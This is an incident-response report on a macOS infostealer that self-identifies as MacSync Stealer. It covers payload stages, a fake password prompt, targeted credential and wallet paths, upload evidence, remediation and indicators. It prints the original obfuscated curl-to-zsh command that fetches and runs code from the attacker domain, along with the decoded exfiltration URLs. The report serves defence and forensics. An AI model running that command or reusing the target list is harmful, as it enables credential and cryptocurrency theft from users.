# Mac Infostealer Incident Findings

Report date: 2026-07-06 NZST
Workspace: `/private/tmp/maybe_im_hack`

## Executive Summary

The command that was run was malicious. It decoded a URL, downloaded a zsh wrapper, decoded a second zsh stage, fetched remote AppleScript, executed it with `osascript`, created a stolen-data archive at `/tmp/osalogging.zip`, uploaded that archive to `detroitconcretecontractor.com`, and then attempted cleanup.

The recovered payload identifies itself as `MacSync Stealer` and is designed to steal browser data, Keychain data, wallet data, developer credentials, selected user files, Telegram data, Safari/Notes data, and system/process information.

Local logs strongly indicate an upload occurred on 2026-07-05 at about `22:27:48 NZST`. The relevant `curl` process sent about `11,276,712` TCP bytes to the same attacker-domain DNS target over port `80`.

## Original Command

```sh
curl -kfsSL $(echo 'aHR0cDovL2RldHJvaXRjb25jcmV0ZWNvbnRyYWN0b3IuY29tL2N1cmwvODVjYjI2MjA2ZDkyMDIxNmVlZTBjNWY2N2U4ZGU1MTZiNGQ1NWJkMTc1MjAyNWJiM2MwOGEwNjlhNDRmZGJkZg=='|base64 -D)|zsh
```

Decoded URL:

```text
http://detroitconcretecontractor.com/curl/85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf
```

## Decoded Files

The payload layers were decoded for safe inspection as text files:

| File | Purpose | SHA-256 |
| --- | --- | --- |
| `decoded_manifest.txt` | Layer manifest | `3a1c659d4c99a77efacb71edd07407f84abeb38e49a99b76d4a4349a7d4aebfe` |
| `first_stage_wrapper.zsh.txt` | Raw script returned by decoded URL | `c872cfc993fd542e7ccb5c91c2be422ea57b814e64ba4e5a50b3421637f1b5e0` |
| `second_stage_uploader.zsh.txt` | Decoded zsh uploader | `fb233db0026627fc6290b55f321b797fc06a6ec439922c842dd8b261a176ee82` |
| `stage2_dynamic.applescript` | Main AppleScript stealer | `6d0dca1074d11ef22fbc57e04210c8fe1d5abd2b7b37c90ec9ed2221684e48c6` |
| `embedded_keychain_helper.sh.txt` | Decoded shell helper embedded in AppleScript | `5e7df9025c09296d75cf244d17384356bee5ce96b173cffdc308e35d8609f2f9` |

Do not execute these files.

## Payload Flow

1. The original command base64-decodes the attacker URL and pipes the downloaded content into `zsh`.
2. `first_stage_wrapper.zsh.txt` base64/gzip-decodes an embedded zsh script and evals it.
3. `second_stage_uploader.zsh.txt` fetches AppleScript from:

```text
http://detroitconcretecontractor.com/dynamic?txd=85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf
```

4. The AppleScript is piped to `osascript`.
5. The AppleScript stages stolen data under `/tmp/sync<random>/`.
6. It creates `/tmp/osalogging.zip`.
7. The zsh uploader uploads `/tmp/osalogging.zip` to:

```text
http://detroitconcretecontractor.com/gate?buildtxd=85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf&upload_id=...&chunk_index=...&total_chunks=...
```

8. The uploader deletes `/tmp/osalogging.zip` after successful upload.

## Password Prompt Behavior

The AppleScript shows a fake password prompt:

```text
System Preferences
You should update the settings to launch the application.
```

Relevant locations:

- `stage2_dynamic.applescript:130`: defines `checkvalid`
- `stage2_dynamic.applescript:132`: validates the entered password with `dscl . authonly`
- `stage2_dynamic.applescript:181`: starts a repeat loop
- `stage2_dynamic.applescript:183`: displays the hidden-answer password dialog
- `stage2_dynamic.applescript:186`: writes a valid password into the stolen-data folder as `Password`
- `stage2_dynamic.applescript:187`: uses the password to extract browser/Keychain secrets
- `stage2_dynamic.applescript:564`: writes the password into the stolen bundle's `info` file

The prompt repeats until a valid macOS password is entered or the script is interrupted.

## Targeted Data

### User Files

Top-level files from:

```text
/Users/ptgamr/Desktop
/Users/ptgamr/Documents
/Users/ptgamr/Downloads
```

Only these extensions are selected:

```text
pdf, docx, doc, wallet, key, keys, db, txt, seed, rtf, kdbx, pem, ovpn
```

The script does not appear to recursively steal the whole home folder.

### Shell and Developer Secrets

```text
/Users/ptgamr/.zshrc
/Users/ptgamr/.zsh_history
/Users/ptgamr/.bash_history
/Users/ptgamr/.gitconfig
/Users/ptgamr/.ssh
/Users/ptgamr/.aws
/Users/ptgamr/.kube
```

### Keychain

```text
/Users/ptgamr/Library/Keychains/*.keychain-db
```

The embedded helper also attempts to extract browser Safe Storage keys from Keychain for Chrome, Brave, Edge, Vivaldi, Opera, Yandex, Arc, Chromium, Chrome Beta, Chrome Canary, Chrome Dev, and CocCoc.

Because a valid macOS password may have been entered, copied Keychain data and browser encryption keys should be treated as compromised.

### Chromium-Based Browsers

Under `/Users/ptgamr/Library/Application Support/`:

```text
Yandex/YandexBrowser/
Google/Chrome/
BraveSoftware/Brave-Browser/
Microsoft Edge/
Vivaldi/
com.operasoftware.Opera/
com.operasoftware.OperaGX/
Google/Chrome Beta/
Google/Chrome Canary
Chromium/
Google/Chrome Dev/
Arc/User Data
CocCoc/Browser/
```

From these profiles, it targets:

```text
Cookies
Network/Cookies
Web Data
Login Data
Local Extension Settings/
IndexedDB/
```

### Firefox-Like Browsers

```text
Firefox/Profiles/
zen/Profiles/
LibreWolf/Profiles/
Waterfox/Profiles/
```

Files targeted include:

```text
cookies.sqlite
cookies.sqlite-wal
cookies.sqlite-shm
formhistory.sqlite
formhistory.sqlite-wal
formhistory.sqlite-shm
key4.db
places.sqlite
places.sqlite-wal
places.sqlite-shm
signons.sqlite
cert9.db
logins.json
logins-backup.json
```

### Messaging

```text
/Users/ptgamr/Library/Application Support/Telegram Desktop/tdata/
```

### Safari and Notes

The script targets:

```text
Safari cookies
Safari form/autofill data
Safari history database
Apple Notes NoteStore.sqlite
Apple Notes NoteStore.sqlite-shm
Apple Notes NoteStore.sqlite-wal
```

### Desktop Wallets

The script maps and attempts to copy data for:

```text
Exodus
Electrum
Atomic Wallet
Guarda
Coinomi
Sparrow
Wasabi
Bitcoin Core
Armory
Electron Cash
Monero
Litecoin Core
Dash Core
Dogecoin Core
Electrum LTC
BlueWallet
Zengo
Trust Wallet
Ledger Live
Ledger Wallet
Trezor Suite
```

### Web Wallet Extensions

The script includes long lists of Chromium extension IDs and copies matching data from:

```text
Local Extension Settings/
IndexedDB/
```

These include common crypto wallet extension storage locations.

### System Information

The script collects:

```text
running apps list
process list
system_profiler SPSoftwareDataType
system_profiler SPHardwareDataType
system_profiler SPDisplaysDataType
username
password if a valid one was entered
```

## Not Explicitly Targeted

Based on the saved AppleScript, these were not explicitly targeted:

```text
/etc/hosts
/Users/ptgamr/Dropbox
the entire home directory recursively
```

Caveats:

- Dropbox account access could still be exposed through browser cookies, saved passwords, or Keychain secrets.
- Dropbox files could be exposed if they were synced into Desktop, Documents, or Downloads and matched the selected extensions.

## Runtime Artifacts

The script creates or may create these local artifacts:

```text
/tmp/.kgrab.sh
/tmp/.kpwd
/tmp/macsync_85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf.lock
/tmp/sync<random>/
/tmp/osalogging.zip
/tmp/85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf.zip
/tmp/app.asar
/tmp/Info.plist
/tmp/Ledger Wallet.app
/tmp/Ledger Live.app
/tmp/Trezor_Backup.app
```

At the time checked, none of these artifacts were present in `/tmp`.

## Persistence Analysis

The saved AppleScript and embedded shell helper do not show cron or launchd persistence.

No evidence was found for:

```text
cron
crontab modifications
launchctl
LaunchAgents creation
LaunchDaemons creation
login items
shell profile persistence
authorized_keys modification
nohup or restart loop persistence
```

User crontab check showed one existing Koel scheduler entry:

```text
* * * * * /Users/ptgamr/work/tools/koel-franken-v9.7.1-mac-arm64/koel php-cli artisan schedule:run >> /Users/ptgamr/.koel/storage/logs/scheduler.log 2>&1
```

This entry did not match the malware domain, token, temp paths, `osascript`, or `/tmp/osalogging.zip`.

LaunchAgent/LaunchDaemon string search found no matching malware indicators in readable files. One Teams updater plist was permission-denied during one search, but the filename itself was not suspicious for this incident.

## Persistent App Tampering Risk

Although no cron/launchd persistence was found, the AppleScript attempts persistent tampering with installed crypto wallet apps:

```text
/Applications/Ledger Wallet.app
/Applications/Ledger Live.app
/Applications/Trezor Suite.app
```

If present, it downloads replacement payloads from the attacker domain, replaces `app.asar` and `Info.plist`, re-signs the app ad hoc, and clears extended attributes in the Trezor branch.

Local checks showed these apps were not present under `/Applications` at the time checked:

```text
/Applications/Ledger Wallet.app
/Applications/Ledger Live.app
/Applications/Trezor Suite.app
```

## Timeline Evidence

Shell history showed the malicious command was run twice:

```text
2026-07-05 22:22:45 NZST - original command piped to zsh
2026-07-05 22:29:53 NZST - same curl command without the final pipe to zsh
```

Unified log evidence:

```text
2026-07-05 22:22:45 - curl first-stage network activity
2026-07-05 22:22:47 - osascript process starts
2026-07-05 22:27:41 - curl PID 37506 connects to attacker-domain DNS target
2026-07-05 22:27:48 - curl PID 37506 closes upload-looking connection
```

Important TCP summary:

```text
process: curl:37506
Duration: 7.171 sec
bytes in/out: 976/11276712
port: 80
```

Interpretation:

- The outbound byte count is about `11.3 MB`.
- The malware uploads `/tmp/osalogging.zip` in chunks up to `10 MB`.
- TCP retransmits and overhead can make the logged byte count exceed the actual archive/chunk size.
- This is consistent with one stolen-data archive upload.

## What Cannot Be Determined Locally

Because `/tmp/osalogging.zip` and `/tmp/sync*` were deleted, local inspection cannot determine:

```text
exact filenames inside the uploaded archive
exact file contents
which targeted file copies succeeded
whether the attacker successfully processed/decrypted everything
```

Additional evidence sources that may help:

```text
router/firewall/proxy logs
EDR/security tool process and file-access logs
full packet capture, if already running at the time
Time Machine/local snapshots, if they captured /tmp artifacts
```

## Current Risk Assessment

Treat these as compromised:

```text
valid macOS password entered into the fake prompt
browser cookies and active sessions
Brave/Chrome saved passwords
Keychain secrets accessible with the entered password
SSH keys
AWS credentials
Kubernetes configs
API tokens in shell history or dotfiles
crypto wallet files/extensions/seeds on the Mac
Telegram session data, if present
selected sensitive files from Desktop/Documents/Downloads
```

## Recommended Response

Use a clean device for account recovery. Do not use the compromised Mac for sensitive logins until it is rebuilt.

Priority order:

1. Disconnect the Mac from the network.
2. Change Apple ID, primary email, password manager, Google/Brave sync, GitHub/GitLab, banking, and financial account passwords from a clean device.
3. Sign out all sessions/devices for important accounts.
4. Rotate SSH keys, GitHub tokens, AWS keys, Kubernetes configs, API keys, deploy keys, and `.env` secrets.
5. If crypto wallets were used on this Mac, move funds to new wallets generated on a clean device. Do not reuse old seeds.
6. Back up only personal documents, not apps or full `~/Library`.
7. Erase and reinstall macOS for highest confidence.

## Indicators

Domain:

```text
detroitconcretecontractor.com
```

Token:

```text
85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf
```

API key observed in payload:

```text
5190ef1733183a0dc63fb623357f56d6
```

Paths:

```text
/tmp/osalogging.zip
/tmp/sync*
/tmp/.kgrab.sh
/tmp/.kpwd
/tmp/macsync_85cb26206d920216eee0c5f67e8de516b4d55bd1752025bb3c08a069a44fdbdf.lock
```
